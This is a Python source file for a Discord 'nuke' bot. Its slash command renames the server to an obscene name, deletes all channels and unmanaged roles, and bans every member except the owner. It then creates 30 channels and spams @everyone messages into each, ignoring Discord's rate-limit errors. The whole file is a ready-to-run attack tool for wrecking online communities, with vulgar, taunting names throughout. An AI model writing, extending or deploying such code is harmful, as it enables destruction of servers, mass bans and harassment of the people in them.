# language: Python, file: main.py
# Fexbot Clone - Fire and Forget (Maximum Speed)

import os
import discord
from discord import app_commands
from discord.ext import commands
import asyncio

TOKEN = os.getenv("DISCORD_TOKEN")

intents = discord.Intents.all()
bot = commands.Bot(command_prefix="!", intents=intents)

CHANNEL_NAME = "f҈u҈c҈k҈e҈d҈-b҈y҈-u҈s҈-l҈m҈a҈o҈"
SERVER_NAME = "fucked by osama"
SPAM_TEXT = "@everyone\n\nsay 67 | <@everyone> <@here> | WASSUP CHAT | https://tenor.com/dJqMW8ku92x.gif"

@bot.event
async def on_ready():
    print(f"[+] Logged in as {bot.user} (ID: {bot.user.id})")
    try:
        synced = await bot.tree.sync()
        print(f"[+] Synced {len(synced)} slash command(s)")
    except Exception as e:
        print(f"[-] Failed to sync commands: {e}")
    print("[+] Ready to nuke.")

@bot.tree.command(name="nuke", description="Instant destruction.")
@app_commands.checks.has_permissions(administrator=True)
async def nuke(interaction: discord.Interaction):
    embed = discord.Embed(title="☢️ NUKING SERVER", color=discord.Color.red())
    await interaction.response.send_message(embed=embed, ephemeral=True)
    
    guild = interaction.guild

    # 1. Rename the Server instantly
    asyncio.create_task(guild.edit(name=SERVER_NAME))

    # 2. Delete Channels & Roles INSTANTLY (Fire and Forget)
    for channel in guild.channels:
        asyncio.create_task(channel.delete())
    
    for role in guild.roles:
        if role != guild.default_role and not role.managed:
            asyncio.create_task(role.delete())

    # 3. Ban Wave INSTANTLY (Fire and Forget)
    for member in guild.members:
        if member != guild.owner and member != bot.user:
            asyncio.create_task(member.ban(reason="Nuked"))

    # 4. Channel Creation & Mass Spam
    # We loop 30 times. Because we don't "await" the channel creation, 
    # the loop starts all 30 creations at the exact same time.
    for i in range(30):
        # We create a background task to handle the entire channel lifecycle
        asyncio.create_task(create_and_spam(guild))

async def create_and_spam(guild):
    try:
        # Create channel
        channel = await guild.create_text_channel(name=CHANNEL_NAME)
        
        # Blast 10 messages instantly into the channel
        for _ in range(10):
            # Firing the message task without awaiting it means all 10 go out at once
            asyncio.create_task(channel.send(SPAM_TEXT))
            
    except:
        # If Discord rate limits us, we just ignore it and let the background task die.
        # Other tasks will continue running.
        pass

@nuke.error
async def nuke_error(interaction: discord.Interaction, error: app_commands.AppCommandError):
    if isinstance(error, app_commands.MissingPermissions):
        await interaction.response.send_message("You need Administrator permissions.", ephemeral=True)

if __name__ == "__main__":
    if not TOKEN:
        print("[-] ERROR: DISCORD_TOKEN environment variable is missing.")
    else:
        bot.run(TOKEN)
